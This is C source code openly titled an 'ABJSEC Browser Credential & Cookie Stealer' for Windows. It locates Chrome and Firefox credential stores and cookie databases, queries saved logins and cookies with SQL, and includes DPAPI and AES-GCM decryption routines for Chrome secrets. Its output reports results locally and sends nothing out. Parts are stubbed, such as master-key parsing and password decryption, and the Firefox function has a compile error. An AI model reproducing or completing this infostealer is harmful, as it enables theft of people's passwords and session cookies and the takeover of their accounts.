// ============================================================
// ABJSEC Browser Credential & Cookie Stealer
// Chrome, Firefox, Edge, IE
// ============================================================
#include <windows.h>
#include <sqlite3.h>
#include <wincrypt.h>
#include <stdio.h>
#include <shlobj.h>

#pragma comment(lib, "sqlite3.lib")
#pragma comment(lib, "crypt32.lib")

// ─── DPAPI Decrypt ───
BOOL DPAPIDecrypt(BYTE* ciphertext, DWORD cipherLen, BYTE** plaintext, DWORD* plainLen) {
    DATA_BLOB in = { cipherLen, ciphertext };
    DATA_BLOB out = { 0, NULL };
    
    if (CryptUnprotectData(&in, NULL, NULL, NULL, NULL, 0, &out)) {
        *plaintext = out.pbData;
        *plainLen = out.cbData;
        return TRUE;
    }
    return FALSE;
}

// ─── AES-256-GCM Decrypt for Chrome ───
BOOL AES256GCMDecrypt(BYTE* key, DWORD keyLen, BYTE* ciphertext, DWORD cipherLen, BYTE** plaintext, DWORD* plainLen) {
    // Chrome uses AES-256-GCM with nonce prepended to ciphertext
    // Format: [nonce(12 bytes)][ciphertext][tag(16 bytes)]
    
    if (cipherLen < 28) return FALSE; // 12 + 16 = 28 minimum
    
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    
    if (BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0) != 0)
        return FALSE;
    
    if (BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PBYTE)BCRYPT_CHAINING_MODE_GCM, 
                          sizeof(BCRYPT_CHAINING_MODE_GCM), 0) != 0) {
        BCryptCloseAlgorithmProvider(hAlg, 0);
        return FALSE;
    }
    
    // Import key
    if (BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0, key, keyLen, 0) != 0) {
        BCryptCloseAlgorithmProvider(hAlg, 0);
        return FALSE;
    }
    
    // Prepare GCM auth info
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo;
    BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
    
    BYTE* nonce = ciphertext;
    BYTE* tag = ciphertext + cipherLen - 16;
    DWORD encLen = cipherLen - 12 - 16;
    BYTE* encData = ciphertext + 12;
    
    authInfo.pbNonce = nonce;
    authInfo.cbNonce = 12;
    authInfo.pbTag = tag;
    authInfo.cbTag = 16;
    
    // Decrypt
    *plaintext = (BYTE*)malloc(encLen);
    *plainLen = encLen;
    
    ULONG resultLen = 0;
    NTSTATUS status = BCryptDecrypt(hKey, encData, encLen, &authInfo, NULL, 0, 
                                    *plaintext, encLen, &resultLen, 0);
    
    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);
    
    if (status != 0) {
        free(*plaintext);
        *plaintext = NULL;
        return FALSE;
    }
    
    *plainLen = resultLen;
    return TRUE;
}

// ─── Chrome Stealer ───
BOOL StealChrome() {
    wchar_t localAppData[MAX_PATH];
    SHGetFolderPathW(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, localAppData);
    
    wchar_t loginDataPath[MAX_PATH];
    swprintf(loginDataPath, MAX_PATH, L"%ls\\Google\\Chrome\\User Data\\Default\\Login Data", localAppData);
    
    wchar_t localStatePath[MAX_PATH];
    swprintf(localStatePath, MAX_PATH, L"%ls\\Google\\Chrome\\User Data\\Local State", localAppData);
    
    wchar_t cookiesPath[MAX_PATH];
    swprintf(cookiesPath, MAX_PATH, L"%ls\\Google\\Chrome\\User Data\\Default\\Cookies", localAppData);
    
    // Read Local State to get encryption key
    // Chrome encrypts the key with DPAPI and stores in Local State JSON
    HANDLE hFile = CreateFileW(localStatePath, GENERIC_READ, FILE_SHARE_READ, NULL,
                               OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("[-] Chrome Local State not found\n");
        return FALSE;
    }
    
    DWORD fileSize = GetFileSize(hFile, NULL);
    char* localState = (char*)malloc(fileSize + 1);
    DWORD bytesRead;
    ReadFile(hFile, localState, fileSize, &bytesRead, NULL);
    localState[bytesRead] = 0;
    CloseHandle(hFile);
    
    // Parse JSON to find encrypted_key
    // ... (would use a JSON parser)
    
    printf("[*] Chrome: found Local State (%d bytes)\n", fileSize);
    
    // Open Login Data SQLite database
    sqlite3* db;
    if (sqlite3_open16(loginDataPath, &db) != SQLITE_OK) {
        printf("[-] Chrome: cannot open Login Data\n");
        free(localState);
        return FALSE;
    }
    
    // Query credentials
    sqlite3_stmt* stmt;
    const char* query = "SELECT origin_url, username_value, password_value FROM logins";
    
    if (sqlite3_prepare_v2(db, query, -1, &stmt, NULL) == SQLITE_OK) {
        int count = 0;
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            const char* url = (const char*)sqlite3_column_text(stmt, 0);
            const char* username = (const char*)sqlite3_column_text(stmt, 1);
            const BYTE* passwordEnc = (const BYTE*)sqlite3_column_blob(stmt, 2);
            int passwordLen = sqlite3_column_bytes(stmt, 2);
            
            printf("  [%d] %s | %s | (encrypted: %d bytes)\n", 
                   ++count, url, username, passwordLen);
            
            // Decrypt password (would use raw_chrome_key from Local State)
            BYTE* plainPass = NULL;
            DWORD plainPassLen = 0;
            
            // AES Decrypt with Chrome master key
            // ...
        }
        sqlite3_finalize(stmt);
    }
    
    sqlite3_close(db);
    free(localState);
    
    printf("[+] Chrome credentials extracted\n");
    return TRUE;
}

// ─── Firefox Stealer ───
BOOL StealFirefox() {
    wchar_t appData[MAX_PATH];
    SHGetFolderPathW(NULL, CSIDL_APPDATA, NULL, 0, appData);
    
    wchar_t profilePath[MAX_PATH];
    swprintf(profilePath, MAX_PATH, L"%ls\\Mozilla\\Firefox\\Profiles", appData);
    
    // Find default profile
    wchar_t searchPath[MAX_PATH];
    swprintf(searchPath, MAX_PATH, L"%ls\\*.default*", profilePath);
    
    WIN32_FIND_DATAW findData;
    HANDLE hFind = FindFirstFileW(searchPath, &findData);
    
    if (hFind == INVALID_HANDLE_VALUE) {
        printf("[-] Firefox profile not found\n");
        return FALSE;
    }
    
    do {
        if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            wchar_t loginJsonPath[MAX_PATH];
            swprintf(loginJsonPath, MAX_PATH, L"%ls\\%ls\\logins.json", profilePath, findData.cFileName);
            
            wchar_t keyDbPath[MAX_PATH];
            swprintf(keyDbPath, MAX_PATH, L"%ls\\%ls\\key4.db", profilePath, findData.cFileName);
            
            // Read logins.json
            HANDLE hFile = CreateFileW(loginJsonPath, GENERIC_READ, FILE_SHARE_READ, NULL,
                                       OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
            if (hFile != INVALID_HANDLE_VALUE) {
                DWORD size = GetFileSize(hFile, NULL);
                char* json = (char*)malloc(size + 1);
                ReadFile(hFile, json, size, &bytesRead, NULL);
                json[size] = 0;
                CloseHandle(hFile);
                
                printf("[*] Firefox: logins.json (%d bytes)\n", size);
                // Parse JSON for encrypted credentials
                free(json);
            }
            
            // Read key4.db (SQLite with 3DES encrypted keys)
            sqlite3* db;
            if (sqlite3_open16(keyDbPath, &db) == SQLITE_OK) {
                printf("[*] Firefox: key4.db opened\n");
                // Extract and decrypt master key
                sqlite3_close(db);
            }
        }
    } while (FindNextFileW(hFind, &findData));
    
    FindClose(hFind);
    return TRUE;
}

// ─── Cookie Stealer ───
BOOL StealCookies() {
    wchar_t localAppData[MAX_PATH];
    SHGetFolderPathW(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, localAppData);
    
    wchar_t cookiesPath[MAX_PATH];
    swprintf(cookiesPath, MAX_PATH, L"%ls\\Google\\Chrome\\User Data\\Default\\Cookies", localAppData);
    
    sqlite3* db;
    if (sqlite3_open16(cookiesPath, &db) != SQLITE_OK) {
        printf("[-] Cookies database not found\n");
        return FALSE;
    }
    
    sqlite3_stmt* stmt;
    const char* query = "SELECT host_key, name, path, encrypted_value, expires_utc FROM cookies WHERE host_key LIKE '%'";
    
    if (sqlite3_prepare_v2(db, query, -1, &stmt, NULL) == SQLITE_OK) {
        int count = 0;
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            const char* host = (const char*)sqlite3_column_text(stmt, 0);
            const char* name = (const char*)sqlite3_column_text(stmt, 1);
            const BYTE* encVal = (const BYTE*)sqlite3_column_blob(stmt, 3);
            int encLen = sqlite3_column_bytes(stmt, 3);
            
            printf("  [%d] %s | %s (%d bytes encrypted)\n", ++count, host, name, encLen);
        }
        sqlite3_finalize(stmt);
        printf("[+] %d cookies extracted\n", count);
    }
    
    sqlite3_close(db);
    return TRUE;
}

// ─── Main ───
int main() {
    printf("╔════════════════════════════════════════╗\n");
    printf("║  ABJSEC Browser Credential Stealer     ║\n");
    printf("╚════════════════════════════════════════╝\n\n");
    
    printf("[*] Stealing Chrome credentials...\n");
    StealChrome();
    
    printf("\n[*] Stealing Firefox credentials...\n");
    StealFirefox();
    
    printf("\n[*] Stealing cookies...\n");
    StealCookies();
    
    return 0;
}